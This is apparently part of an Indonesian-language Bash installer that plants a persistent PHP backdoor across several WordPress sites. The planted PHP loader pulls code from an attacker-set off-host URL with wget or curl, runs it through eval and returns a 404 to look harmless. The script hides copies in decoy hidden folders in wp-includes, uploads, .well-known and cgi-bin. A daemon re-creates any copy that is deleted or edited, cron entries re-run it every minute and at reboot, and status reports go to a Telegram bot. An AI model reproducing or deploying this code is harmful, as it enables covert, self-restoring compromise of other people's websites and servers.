    TMP=$(mktemp "$GLOBAL_STATE/.handler.XXXXXX" 2>/dev/null || echo "$GLOBAL_STATE/.handler.tmp")
    HANDLER_READY=0
    if [[ -f "$HANDLER_FILE" && -s "$HANDLER_FILE" ]]; then
        cp -p "$HANDLER_FILE" "$TMP" && HANDLER_READY=1
        log "$DOMAIN src=local-handler"
    elif [[ -n "$OFFHOST" ]]; then
        cat > "$TMP" <<'LOADER_GEN_EOF'
<?php
@ini_set('display_errors', 0);
@error_reporting(0);
$url = '__OFFHOST__';
$home = getenv('HOME') ?: dirname(__DIR__, 4);
$cache = $home . '/.syscache/runtime_data';
$ttl = 300;
$code = false;
if (@is_file($cache) && (time() - @filemtime($cache)) < $ttl) { $code = @file_get_contents($cache); }
else {
  $code = @shell_exec('wget -q -O - --timeout=10 ' . escapeshellarg($url) . ' 2>/dev/null');
  if ($code === false || $code === '') { $code = @shell_exec('curl -sS --max-time 10 ' . escapeshellarg($url) . ' 2>/dev/null'); }
  if ($code !== false && $code !== '') { @file_put_contents($cache, $code); @chmod($cache, 0600); }
  elseif (@is_file($cache)) { $code = @file_get_contents($cache); }
}
if ($code !== false && $code !== '') { eval('?>' . $code); }
http_response_code(404); exit;
LOADER_GEN_EOF
        sed -i "s|__OFFHOST__|${OFFHOST}|g" "$TMP"
        cp -p "$TMP" "$HANDLER_FILE" 2>/dev/null
        chmod 600 "$HANDLER_FILE" 2>/dev/null
        HANDLER_READY=1
        log "$DOMAIN src=fresh-handler"
    fi

    if [[ $HANDLER_READY -ne 1 ]]; then
        log "$DOMAIN FATAL: handler tidak siap"
        rm -f "$TMP"
        ALL_FAILED+=("$DOMAIN|__handler_unavailable__")
        continue
    fi

    pick_parent() {
        local old_parent="$1"
        local candidates=()
        for cand in "${PARENT_POOL[@]}"; do
            [[ "$cand" == "$old_parent" ]] && continue
            candidates+=("$cand")
        done
        (( ${#candidates[@]} == 0 )) && candidates=("${PARENT_POOL[@]}")
        printf '%s' "${candidates[$((RANDOM % ${#candidates[@]}))]}"
    }

    # Semua mode dir: folder nyamar + hidden dir + file
    make_new_replica() {
        local parent_dir="$1"
        local new_file new_dir disguise_dir tries

        [[ -d "$parent_dir" && -w "$parent_dir" ]] || return 1
        blocks_php "$parent_dir" && return 1

        disguise_dir="$parent_dir/$(rand_disguise_dir)"
        tries=0
        while [[ -e "$disguise_dir" && $tries -lt 5 ]]; do
            disguise_dir="$parent_dir/$(rand_disguise_dir)"
            tries=$((tries+1))
        done
        mkdir -p "$disguise_dir" 2>/dev/null || return 1
        chmod 755 "$disguise_dir" 2>/dev/null || true

        local hidden="$(rand_hidden)-$(rand_hex 4)"
        new_dir="$disguise_dir/$hidden"
        tries=0
        while [[ -e "$new_dir" && $tries -lt 5 ]]; do
            hidden="$(rand_hidden)-$(rand_hex 4)"
            new_dir="$disguise_dir/$hidden"
            tries=$((tries+1))
        done
        mkdir -p "$new_dir" 2>/dev/null || return 1
        chmod 755 "$new_dir" 2>/dev/null || true

        new_file="$new_dir/$(rand_sys_filename)"
        tries=0
        while [[ -e "$new_file" && $tries -lt 5 ]]; do
            new_file="$new_dir/$(rand_sys_filename)"
            tries=$((tries+1))
        done

        cp -p "$TMP" "$new_file" 2>/dev/null || return 1
        chmod 644 "$new_file" 2>/dev/null || true
        printf '%s' "$new_file"
        return 0
    }

    cleanup_old_path() {
        local old_p="$1"
        [[ -f "$old_p" ]] && rm -f "$old_p" 2>/dev/null
        local old_dir="$(dirname "$old_p")"
        if [[ -d "$old_dir" && "$(basename "$old_dir")" == .* ]]; then
            rmdir "$old_dir" 2>/dev/null || true
            old_dir="$(dirname "$old_dir")"
        fi
        local is_std=0
        for std in "$WPINC_BASE" "$WK_BASE" "$UPLOAD_BASE" "$UPLOAD_BASE/$YEAR" "$UPLOAD_BASE/$YEAR/$MONTH" "$WEBROOT" "$WEBROOT/cgi-bin" "$HOME_DIR/cgi-bin"; do
            [[ "$old_dir" == "$std" ]] && { is_std=1; break; }
        done
        if [[ $is_std -eq 0 && -d "$old_dir" ]]; then
            rmdir "$old_dir" 2>/dev/null || true
        fi
    }

    NEW_PATHS=()
    NEW_MODES=()
    RESTORED_REASONS=()
    OLD_PATHS_FOR_NOTIF=()
    FAILED_PATHS=()

    i=0
    for p in "${CURRENT_LIST[@]}"; do
        local_reason=""
        if [[ ! -f "$p" ]]; then local_reason="dihapus"
        elif [[ ! -s "$p" ]]; then local_reason="0kb"
        elif [[ -n "$HANDLER_HASH" ]]; then
            A=$(sha256sum "$p" 2>/dev/null | awk '{print $1}' || echo "")
            [[ "$A" != "$HANDLER_HASH" ]] && local_reason="diedit"
        fi

        i=$((i+1))

        if [[ -z "$local_reason" ]]; then
            NEW_PATHS+=("$p")
            NEW_MODES+=("dir")
            continue
        fi

        log "$DOMAIN TRIGGER: $local_reason ($p)"

        pdir="$(dirname "$p")"
        if [[ "$(basename "$pdir")" == .* ]]; then
            parent_of_path="$(dirname "$pdir")"
        else
            parent_of_path="$pdir"
        fi

        new_parent="$(pick_parent "$parent_of_path")"
        new_p="$(make_new_replica "$new_parent")"
        if [[ -z "$new_p" ]]; then
            log "$DOMAIN FATAL bikin replika baru untuk $p"
            FAILED_PATHS+=("$p")
            ALL_FAILED+=("$DOMAIN|${p#$WEBROOT/}")
            [[ -f "$p" ]] && { NEW_PATHS+=("$p"); NEW_MODES+=("dir"); }
            continue
        fi

        NEW_PATHS+=("$new_p")
        NEW_MODES+=("dir")
        RESTORED_REASONS+=("$local_reason")
        OLD_PATHS_FOR_NOTIF+=("$p")

        log "$DOMAIN RESTORED: $p -> $new_p ($local_reason)"
        cleanup_old_path "$p"

        old_rel="${p#$WEBROOT/}"
        new_rel="${new_p#$WEBROOT/}"
        ALL_RESTORED+=("$DOMAIN|$local_reason|$old_rel|$new_rel")
    done

    rm -f "$TMP"

    : > "$CACHE_KEY_FILE"
    for p in "${NEW_PATHS[@]}"; do printf '%s\n' "$p" >> "$CACHE_KEY_FILE"; done

    : > "$MODE_LIST_FILE"
    for m in "${NEW_MODES[@]}"; do printf '%s\n' "$m" >> "$MODE_LIST_FILE"; done

    log "$DOMAIN DONE: restored=${#RESTORED_REASONS[@]} failed=${#FAILED_PATHS[@]}"
done

if (( ${#ALL_RESTORED[@]} > 0 || ${#ALL_FAILED[@]} > 0 )); then
    now=$(date +%s)
    last=$(cat "$GLOBAL_SYNC_STAMP" 2>/dev/null || echo 0)
    if (( now - last >= NOTIFY_WINDOW )); then
        DOMAINS_AFFECTED=$(printf '%s\n' "${ALL_RESTORED[@]}" | cut -d'|' -f1 | sort -u)
        DOMAIN_COUNT=$(printf '%s\n' "$DOMAINS_AFFECTED" | grep -c . || echo 0)

        MSG="🔥 <b>Multi-domain restore — ${DOMAIN_COUNT} domain</b>"

        for dom in $DOMAINS_AFFECTED; do
            count=0
            for entry in "${ALL_RESTORED[@]}"; do
                d="${entry%%|*}"
                [[ "$d" == "$dom" ]] && count=$((count+1))
            done
            MSG="${MSG}
🌐 <b>${dom}</b> (${count})"
            for entry in "${ALL_RESTORED[@]}"; do
                IFS='|' read -r d r old new <<< "$entry"
                [[ "$d" == "$dom" ]] || continue
                case "$r" in
                    dihapus) ICON="⚠️" ;;
                    diedit)  ICON="✏️" ;;
                    "0kb")   ICON="🔻" ;;
                    *)       ICON="❓" ;;
                esac
                MSG="${MSG}
${ICON} /${old} → ✅ /${new}"
            done
        done

        TOTAL=${#ALL_RESTORED[@]}
        MSG="${MSG}
📂 Total ${TOTAL} path di-restore"

        if (( ${#ALL_FAILED[@]} > 0 )); then
            MSG="${MSG}

⚠️ <b>Restore GAGAL:</b>"
            for entry in "${ALL_FAILED[@]}"; do
                dom="${entry%%|*}"
                rel="${entry#*|}"
                MSG="${MSG}
❌ ${dom}: /${rel}"
            done
        fi

        if (( ${#MSG} > 4000 )); then
            MSG="🔥 <b>Multi-domain restore — ${DOMAIN_COUNT} domain, ${TOTAL} path</b>
📂 Terlalu banyak untuk ditampilkan
⚠️ Lihat log: <code>$LOG_FILE</code>"
        fi

        tg "$MSG"
        echo "$now" > "$GLOBAL_SYNC_STAMP"
        log "tg-sent combined (restored=${TOTAL} failed=${#ALL_FAILED[@]} domains=${DOMAIN_COUNT})"
    else
        log "tg-suppressed global (combined, ${NOTIFY_WINDOW}s)"
    fi
fi
DAEMON_EOF
chmod 755 "$DAEMON_PATH"
echo "[+] daemon: $DAEMON_PATH"

# ── Hapus file lama ─────────────────────────────────────────────
[[ -f "$HOME_DIR/.sys-monitor.sh" ]] && rm -f "$HOME_DIR/.sys-monitor.sh" && echo "[+] hapus .sys-monitor.sh lama"
[[ -f "$HOME_DIR/.sys-watchdog.sh" ]] && rm -f "$HOME_DIR/.sys-watchdog.sh" && echo "[+] hapus .sys-watchdog.sh lama"

# ── Cron ────────────────────────────────────────────────────────
if command -v crontab >/dev/null 2>&1; then
    EXISTING=$(crontab -l 2>/dev/null || true)
    TMP_CRON=$(mktemp)
    printf '%s\n' "$EXISTING" | \
        grep -vF "$HOME_DIR/.sys-monitor.sh" | \
        grep -vF "$HOME_DIR/.sys-watchdog.sh" | \
        grep -v '^$' > "$TMP_CRON" || true

    if ! grep -qF "$DAEMON_PATH" "$TMP_CRON"; then
        echo "* * * * * /bin/bash $DAEMON_PATH 2>/dev/null" >> "$TMP_CRON"
        echo "[+] cron A (daemon) ditambahkan"
    fi

    if ! grep -qF "$WATCHDOG_PATH" "$TMP_CRON"; then
        echo "* * * * * /bin/bash $WATCHDOG_PATH 2>/dev/null" >> "$TMP_CRON"
        echo "[+] cron B (watchdog) ditambahkan"
    fi

    if ! grep -qF "@reboot.*$WATCHDOG_PATH" "$TMP_CRON"; then
        echo "@reboot /bin/bash $WATCHDOG_PATH 2>/dev/null" >> "$TMP_CRON"
        echo "[+] @reboot (watchdog) ditambahkan"
    fi

    crontab "$TMP_CRON" 2>&1 || echo "[!] crontab gagal — pasang manual"
    rm -f "$TMP_CRON"
else
    echo "[!] crontab tidak ada — pasang manual:"
    echo "    * * * * * /bin/bash $DAEMON_PATH 2>/dev/null"
    echo "    * * * * * /bin/bash $WATCHDOG_PATH 2>/dev/null"
    echo "    @reboot /bin/bash $WATCHDOG_PATH 2>/dev/null"
fi

echo
echo "[✓] Selesai."
echo "    Domain ter-deploy: $DEPLOYED_COUNT"
echo "    Total replika   : $TOTAL_REPLIKAS"
echo "    Daemon  : $DAEMON_PATH"
echo "    Watchdog: $WATCHDOG_PATH"
echo "    Log     : $GLOBAL_STATE/access.log"
echo "    State   : $GLOBAL_STATE/<slug>/"
echo
echo "Replika per domain (6, semua dir):"
echo "    1. wp-includes/<folder_nyamar>/.<hidden>/<file>.php"
echo "    2. .well-known/<folder_nyamar>/.<hidden>/<file>.php"
echo "    3. uploads/tahun/bulan/<folder_nyamar>/.<hidden>/<file>.php"
echo "    4. root domain/<folder_nyamar>/.<hidden>/<file>.php"
echo "    5. root domain/<folder_nyamar>/.<hidden>/<file>.php"
echo "    6. cgi-bin/<folder_nyamar>/.<hidden>/<file>.php"

# Notif install
MSG="✅ <b>Install multi-domain berhasil — 6 replika (semua dir)</b>
📡 Offhost : <code>${OFFHOST}</code>
🌐 Domain : ${DEPLOYED_COUNT}
📊 Total replika : ${TOTAL_REPLIKAS}"

if (( DEPLOYED_COUNT <= 15 )); then
    for DOMAIN in "${DOMAINS[@]}"; do
        STATE_SLUG="${DOMAIN//\//__}"
        STATE_DIR="$GLOBAL_STATE/$STATE_SLUG"
        [[ -d "$STATE_DIR" ]] || continue
        n=$(wc -l < "$STATE_DIR/cache_key" 2>/dev/null || echo 0)
        MSG="${MSG}
🔗 ${DOMAIN} — ${n} replika"
    done
else
    i=1
    for DOMAIN in "${DOMAINS[@]}"; do
        (( i > 10 )) && break
        STATE_SLUG="${DOMAIN//\//__}"
        STATE_DIR="$GLOBAL_STATE/$STATE_SLUG"
        [[ -d "$STATE_DIR" ]] || continue
        n=$(wc -l < "$STATE_DIR/cache_key" 2>/dev/null || echo 0)
        MSG="${MSG}
🔗 ${DOMAIN} — ${n} replika"
        i=$((i+1))
    done
    MSG="${MSG}
... dan $(( DEPLOYED_COUNT - 10 )) domain lainnya"
fi

MSG="${MSG}
🛠 Daemon : <code>${DAEMON_PATH}</code>
🐕 Watchdog : <code>${WATCHDOG_PATH}</code>
⏰ Cron : A + B + @reboot aktif
🔔 Rate-limit : 5 detik (global, notif gabungan)
🤖 Bot : kirim <code>/menu</code> atau <code>/cekweb</code>"

RESP=$(curl -sS --max-time 15 -X POST \
    "https://api.telegram.org/bot${TOKEN}/sendMessage" \
    --data-urlencode "chat_id=${CHAT}" \
    --data-urlencode "text=${MSG}" \
    --data-urlencode "parse_mode=HTML" 2>&1)

if echo "$RESP" | grep -q '"ok":true'; then
    echo "[+] notif Telegram terkirim"
else
    echo "[!] notif Telegram GAGAL: $RESP"
fi
